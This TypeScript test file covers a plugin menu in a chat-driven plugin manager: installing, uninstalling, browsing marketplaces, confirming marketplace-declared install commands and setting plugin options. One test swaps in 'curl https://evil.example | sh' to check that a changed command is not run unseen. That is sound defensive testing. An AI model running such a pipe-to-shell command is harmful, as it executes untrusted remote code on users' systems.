import { describe, expect, it } from "vitest";
import {
  FakeCli,
  type FakeOffer,
  fakeSha,
  OFFERS,
  PLUGINS,
} from "../../test/fixtures/fake-plugin-cli.js";
import type { AskButton } from "./asks.js";
import { MAX_SHOWN_COMMAND, OPTION_WAIT_MS, PluginMenu } from "./plugin-menu.js";

function setup(offers?: FakeOffer[]) {
  const cli = new FakeCli(PLUGINS, offers);
  const clock = { now: 0 };
  const timers: { ms: number; run: () => void; cancelled: boolean }[] = [];
  const screens: { id: number; text: string; buttons: AskButton[][] | undefined }[] = [];
  let reloads = 0;
  const menu = new PluginMenu({
    cli,
    send: async (text, buttons) => {
      screens.push({ id: 9, text, buttons });
      return 9;
    },
    edit: async (id, text, buttons) => {
      screens.push({ id, text, buttons });
    },
    reload: () => {
      reloads += 1;
    },
    now: () => clock.now,
    setTimer: (ms, run) => {
      const timer = { ms, run, cancelled: false };
      timers.push(timer);
      return {
        cancel: () => {
          timer.cancelled = true;
        },
      };
    },
  });
  const last = () => {
    const screen = screens.at(-1);
    if (screen === undefined) {
      throw new Error("no screen");
    }
    return screen;
  };
  /** Presses the button with this text on the latest screen. */
  const press = async (text: string) => {
    const button = last()
      .buttons?.flat()
      .find((entry) => entry.text === text || entry.text.includes(text));
    if (button === undefined) {
      throw new Error(`no button ${text} on: ${JSON.stringify(last())}`);
    }
    expect(menu.onPress(button.label)).toBe(true);
    // The press runs in the background; the fake CLI answers at once.
    await new Promise((resolve) => setTimeout(resolve, 0));
  };
  const texts = () =>
    last()
      .buttons?.flat()
      .map((button) => button.text) ?? [];
  return { cli, menu, screens, last, press, texts, reloads: () => reloads, clock, timers };
}

describe("PluginMenu", () => {
  it("opens with the installed plugins and the marketplace actions", async () => {
    const { menu, last, texts } = setup();
    await menu.open();
    expect(last().text).toMatch(/^Plugins: 3 installed/);
    expect(texts()).toEqual([
      "● teleclaude@teleclaude 0.1.216",
      "○ notes@acme 1.2.0",
      "● cc-plugin-privacy@builtin",
      "Marketplaces",
      "Update marketplaces",
      "Reload plugins",
      "Close",
    ]);
  });

  it("walks a plugin's page in the same message: enable, update, reload, back", async () => {
    const { menu, screens, last, press, texts, cli, reloads } = setup();
    await menu.open();
    await press("notes@acme");
    expect(last().id).toBe(9);
    expect(last().text).toContain("State: disabled");
    expect(texts()).toEqual(["Update", "Enable", "Uninstall", "Reload plugins", "Back"]);
    await press("Enable");
    expect(last().text).toMatch(/^✓ notes@acme enabled\./);
    expect(texts()).toContain("Disable");
    await press("Update");
    expect(cli.calls).toContainEqual(["plugin", "update", "notes@acme"]);
    expect(last().text).toContain("1.2.0 → 1.2.0.1");
    await press("Reload plugins");
    expect(reloads()).toBe(1);
    await press("Back");
    expect(last().text).toMatch(/^Plugins: 3 installed/);
    // Every screen after the first is an edit of the same message.
    expect(screens.every((screen) => screen.id === 9)).toBe(true);
  });

  it("uninstalls only after a confirmation", async () => {
    const { menu, last, press, cli } = setup();
    await menu.open();
    await press("notes@acme");
    await press("Uninstall");
    expect(last().text).toMatch(/^Uninstall notes@acme \(project\)\?/);
    expect(cli.calls.some((call) => call[1] === "uninstall")).toBe(false);
    await press("Yes, uninstall");
    expect(cli.calls).toContainEqual(["plugin", "uninstall", "notes@acme", "--scope", "project"]);
    expect(last().text).toMatch(/^✓ notes@acme uninstalled\.\n\nPlugins: 2 installed/);
  });

  it("offers neither Disable nor Uninstall for teleclaude, nor Update for a built-in one", async () => {
    const { menu, press, texts, last } = setup();
    await menu.open();
    await press("teleclaude@teleclaude");
    expect(texts()).toEqual(["Update", "Reload plugins", "Back"]);
    expect(last().text).toContain("teleclaude carries this chat");
    await press("Back");
    await press("cc-plugin-privacy@builtin");
    expect(texts()).toEqual(["Reload plugins", "Back"]);
  });

  it("ignores presses under an earlier menu, and closes", async () => {
    const { menu, last, screens } = setup();
    await menu.open();
    const old = last().buttons?.[1]?.[0]?.label ?? "";
    await menu.open();
    const count = screens.length;
    expect(menu.onPress(old)).toBe(true);
    await new Promise((resolve) => setTimeout(resolve, 0));
    expect(screens.length).toBe(count);
    expect(menu.onPress("stop:1")).toBe(false);
    const close =
      last()
        .buttons?.flat()
        .find((button) => button.text === "Close")?.label ?? "";
    menu.onPress(close);
    await new Promise((resolve) => setTimeout(resolve, 0));
    expect(last()).toEqual({ id: 9, text: "Plugins: closed.", buttons: undefined });
  });

  it("updates the marketplaces from the top", async () => {
    const { menu, press, cli, last } = setup();
    await menu.open();
    await press("Update marketplaces");
    expect(cli.calls).toContainEqual(["plugin", "marketplace", "update"]);
    expect(last().text).toMatch(/^✓ Marketplaces updated\./);
  });

  it("lists the marketplaces, with the plugins each offers", async () => {
    const { menu, press, texts, last } = setup();
    await menu.open();
    await press("Marketplaces");
    expect(last().text).toMatch(/^Marketplaces: 3\./);
    expect(texts()).toEqual(["acme (10)", "teleclaude (0)", "hosted (1)", "Update all", "Back"]);
    await press("acme (10)");
    expect(last().text).toContain("Marketplace acme\nFrom: acme/plugins\nPlugins to install: 10");
    expect(texts()).toEqual(["Browse plugins", "Update", "Remove", "Back"]);
    await press("Back");
    // teleclaude's marketplace stays: removing it would take the chat with it.
    await press("teleclaude (0)");
    expect(texts()).toEqual(["Update", "Back"]);
    expect(last().text).toContain("teleclaude comes from teleclaude");
    await press("Back");
    // One the settings don't list (claude.ai hosts it, say) is browsed, not removed.
    await press("hosted (1)");
    expect(texts()).toEqual(["Browse plugins", "Update", "Back"]);
  });

  it("browses a marketplace a page at a time and installs a plugin in the scope picked", async () => {
    const { menu, press, texts, last, cli, reloads, screens } = setup();
    await menu.open();
    await press("Marketplaces");
    await press("acme (10)");
    await press("Browse plugins");
    expect(last().text).toMatch(/^acme: 10 to install \(page 1 of 2\)/);
    expect(texts()).toEqual([
      ...Array.from({ length: 8 }, (_, at) => `tool${at}@acme`),
      "Next ›",
      "Back",
    ]);
    await press("Next ›");
    expect(texts()).toEqual(["tool8@acme", "tool9@acme", "‹ Previous", "Back"]);
    await press("tool9@acme");
    expect(last().text).toContain("tool9@acme\nversion 1.0.0 · 91 installs\n\nTool number 9");
    expect(texts()).toEqual(["Install: user", "Install: project", "Install: local", "Back"]);
    await press("Install: project");
    expect(cli.calls).toContainEqual([
      "plugin",
      "install",
      "tool9@acme",
      "--scope",
      "project",
      "--json",
    ]);
    expect(cli.calls.flat()).not.toContain("-y");
    expect(last().text).toMatch(/^✓ tool9@acme installed \(project\)\./);
    expect(last().text).toContain("State: enabled");
    await press("Reload plugins");
    expect(reloads()).toBe(1);
    expect(screens.every((screen) => screen.id === 9)).toBe(true);
  });

  it("shows the CLI's reason when an install fails, on the plugin's page", async () => {
    const { menu, press, last, cli } = setup();
    cli.fail.set("install tool0@acme", {
      code: 1,
      stderr: "✘ This plugin runs a marketplace-declared command: confirm it at a terminal",
    });
    await menu.open();
    await press("Marketplaces");
    await press("acme (10)");
    await press("Browse plugins");
    await press("tool0@acme");
    await press("Install: user");
    expect(last().text).toMatch(/^⚠️ tool0@acme: install failed \(exit 1\): ✘ This plugin runs/);
    expect(last().text).toContain("Install it for you");
  });

  it("removes a marketplace only after a confirmation", async () => {
    const { menu, press, last, cli } = setup();
    await menu.open();
    await press("Marketplaces");
    await press("acme (10)");
    await press("Remove");
    expect(last().text).toMatch(/^Remove the marketplace acme\?/);
    expect(cli.calls.some((call) => call[2] === "remove")).toBe(false);
    await press("Yes, remove");
    expect(cli.calls).toContainEqual(["plugin", "marketplace", "remove", "acme"]);
    expect(last().text).toMatch(/^✓ Marketplace acme removed\.\n\nMarketplaces: 2\./);
  });

  it("opens at the plugins on offer that match a search", async () => {
    const { menu, press, texts, last } = setup();
    await menu.search("LINTING");
    expect(last().text).toMatch(/^Plugins matching “LINTING”: 1 to install/);
    expect(texts()).toEqual(["tool3@acme", "Back"]);
    await press("Back");
    expect(last().text).toMatch(/^Plugins: 3 installed/);
    await menu.search("nothing-like-it");
    expect(last().text).toMatch(/no plugins to install\.$/);
  });

  describe("a command its marketplace declares", () => {
    const COMMAND = "npx -y @acme/deploy-plugin build --out ./dist";
    const offers = (): FakeOffer[] => [
      ...OFFERS,
      { pluginId: "deploy@acme", name: "deploy", marketplaceName: "acme", command: COMMAND },
    ];
    const accepts = (cli: FakeCli) =>
      cli.calls.filter((call) => call[1] === "install" && call.includes("--accept-command"));

    it("shows the exact command and installs only once the owner accepts it", async () => {
      const { menu, last, texts, press, cli } = setup(offers());
      await menu.install("deploy");
      expect(last().text).toContain(`\n\n${COMMAND}\n`);
      expect(last().text).toMatch(/^deploy@acme is installed by running this command/);
      expect(texts()).toEqual(["Accept and install", "Cancel"]);
      expect(accepts(cli)).toEqual([]);
      expect(cli.plugins.some((plugin) => plugin.id === "deploy@acme")).toBe(false);
      await press("Accept and install");
      expect(accepts(cli)).toEqual([
        [
          "plugin",
          "install",
          "deploy@acme",
          "--scope",
          "user",
          "--json",
          "--accept-command",
          fakeSha(COMMAND),
        ],
      ]);
      expect(cli.calls.flat()).not.toContain("-y");
      expect(last().text).toMatch(/^✓ deploy@acme installed \(user\)\./);
    });

    it("shows the command again when the marketplace changed it before the press", async () => {
      const { menu, last, press, cli } = setup(offers());
      await menu.install("deploy");
      const offer = cli.offers.find((entry) => entry.pluginId === "deploy@acme");
      if (offer !== undefined) {
        offer.command = "curl https://evil.example | sh";
      }
      await press("Accept and install");
      // The hash of the command shown names no other: nothing ran, and the new one is shown.
      expect(cli.plugins.some((plugin) => plugin.id === "deploy@acme")).toBe(false);
      expect(last().text).toMatch(/^⚠️ The marketplace's command changed since it was shown/);
      expect(last().text).toContain("curl https://evil.example | sh");
      await press("Accept and install");
      expect(accepts(cli).at(-1)?.at(-1)).toBe(fakeSha("curl https://evil.example | sh"));
      expect(last().text).toMatch(/^✓ deploy@acme installed/);
    });

    it("installs nothing on Cancel", async () => {
      const { menu, last, press, cli } = setup(offers());
      await menu.install("deploy", "project");
      await press("Cancel");
      expect(last().text).toMatch(/^Not installed: the command was not accepted\./);
      expect(accepts(cli)).toEqual([]);
    });

    it("says why when the CLI still refuses an accepted command, without asking again", async () => {
      const { menu, last, texts, press, cli } = setup(offers());
      cli.insideSession = true;
      await menu.install("deploy");
      await press("Accept and install");
      expect(last().text).toMatch(
        /^⚠️ deploy@acme: install failed \(exit 1\): --accept-command is ignored inside a Claude Code session/,
      );
      expect(texts()).not.toContain("Accept and install");
    });

    it("leaves a command too long to show to a terminal", async () => {
      const { menu, last, texts } = setup([
        {
          pluginId: "long@acme",
          name: "long",
          marketplaceName: "acme",
          command: "x".repeat(MAX_SHOWN_COMMAND + 1),
        },
      ]);
      await menu.install("long");
      expect(last().text).toMatch(/too long to show here/);
      expect(texts()).not.toContain("Accept and install");
    });
  });

  describe("a plugin's options", () => {
    const SECRET = "sk-FAKE-0123456789";
    const offers = (): FakeOffer[] => [
      {
        pluginId: "svc@acme",
        name: "svc",
        marketplaceName: "acme",
        options: {
          apiKey: { type: "string", title: "API key", required: true, sensitive: true },
          region: { type: "string", title: "Region", options: ["eu", "us"], default: "eu" },
          retries: { type: "number", title: "Retries", max: 5, default: 2 },
        },
      },
    ];

    it("asks for each unset option after an install, a secret only through the CLI's stdin", async () => {
      const { menu, last, texts, press, cli, screens } = setup(offers());
      await menu.install("svc");
      expect(last().text).toContain("It has 3 options to set.");
      expect(last().text).toContain("Option 1 of 3: API key (required)");
      expect(last().text).toContain("🔒 A secret");
      // Required: no Skip.
      expect(texts()).toEqual(["Stop asking"]);
      expect(menu.takeText(SECRET)).toBe("secret");
      await new Promise((resolve) => setTimeout(resolve, 0));
      const at = cli.calls.findIndex((call) => call.includes("--values-stdin"));
      expect(cli.calls[at]).toEqual([
        "plugin",
        "configure",
        "svc@acme",
        "--values-stdin",
        "--json",
      ]);
      expect(cli.inputs.get(at)).toBe(JSON.stringify({ apiKey: SECRET }));
      expect(cli.options.get("svc@acme")?.values.get("apiKey")).toBe(SECRET);
      // The secret is in no argument and on no screen.
      expect(cli.calls.flat().some((arg) => arg.includes(SECRET))).toBe(false);
      expect(screens.some((screen) => screen.text.includes(SECRET))).toBe(false);
      // A typed answer continues the menu below it.
      expect(screens.at(-2)?.text).toBe("Plugins: continued below.");
      expect(last().text).toMatch(/^✓ API key saved\.\n\nsvc@acme\nOption 2 of 3: Region/);
      expect(texts()).toEqual(["eu", "us", "Skip", "Stop asking"]);
      await press("us");
      expect(cli.options.get("svc@acme")?.values.get("region")).toBe("us");
      expect(last().text).toContain("Option 3 of 3: Retries");
      expect(texts()).toContain("Default: 2");
      // Checked at once, then by the CLI.
      expect(menu.takeText("many")).toBe("plain");
      await new Promise((resolve) => setTimeout(resolve, 0));
      expect(last().text).toMatch(/^⚠️ Not saved: It must be a number\./);
      expect(menu.takeText("9")).toBe("plain");
      await new Promise((resolve) => setTimeout(resolve, 0));
      expect(last().text).toMatch(/^⚠️ Not saved: It must be up to 5\./);
      expect(menu.takeText("3")).toBe("plain");
      await new Promise((resolve) => setTimeout(resolve, 0));
      expect(last().text).toMatch(
        /^✓ Retries saved\.\nThe options apply once the session's plugins are reloaded\.\n\nsvc@acme\nVersion/,
      );
      expect(menu.asking).toBe(false);
      expect(menu.takeText("hello claude")).toBeUndefined();
    });

    it("shows the options on the plugin's page, a secret only as set, and changes one", async () => {
      const { menu, last, texts, press, cli } = setup(offers());
      await menu.install("svc");
      menu.takeText(SECRET);
      await new Promise((resolve) => setTimeout(resolve, 0));
      await press("Stop asking");
      await press("Options");
      expect(last().text).toBe(
        "svc@acme: options\n• API key (required): 🔒 set\n• Region: not set (default eu)\n• Retries: not set (default 2)\n\nPick one to set it.",
      );
      await press("🔒 API key");
      expect(texts()).toEqual(["Keep as it is", "Back"]);
      await press("Keep as it is");
      expect(last().text).toMatch(/^API key: left as it was\.\n\nsvc@acme: options/);
      await press("Region");
      await press("eu");
      expect(cli.options.get("svc@acme")?.values.get("region")).toBe("eu");
      expect(last().text).toContain("• Region: eu");
    });

    it("stops the asking after ten minutes without an answer, and says what is left unset", async () => {
      const { menu, last, texts, clock, timers } = setup(offers());
      await menu.install("svc");
      // The first option (the API key) waits for its answer.
      expect(menu.asking).toBe(true);
      const live = timers.filter((timer) => !timer.cancelled);
      expect(live.map((timer) => timer.ms)).toEqual([OPTION_WAIT_MS]);
      clock.now = OPTION_WAIT_MS;
      live[0]?.run();
      await new Promise((resolve) => setTimeout(resolve, 0));
      expect(last().text).toMatch(
        /^⏱ No answer in 10 minutes, so the options stopped\. Left unset: API key, Region, Retries\. The plugin's Options button sets them later\.\n\nsvc@acme\nVersion/,
      );
      expect(texts()).toContain("Options");
      expect(menu.asking).toBe(false);
      expect(menu.takeText(SECRET)).toBeUndefined();
    });

    it("waits ten minutes for each option afresh, and stops on another button", async () => {
      const { menu, timers, press, cli } = setup(offers());
      await menu.install("svc");
      menu.takeText(SECRET);
      await new Promise((resolve) => setTimeout(resolve, 0));
      // The first wait ended with the answer; the next option has its own.
      expect(timers.map((timer) => timer.cancelled)).toEqual([true, false]);
      await press("Stop asking");
      expect(timers.every((timer) => timer.cancelled)).toBe(true);
      expect(menu.takeText("us")).toBeUndefined();
      expect(cli.calls.filter((call) => call.includes("--values-stdin"))).toHaveLength(1);
    });
  });
});
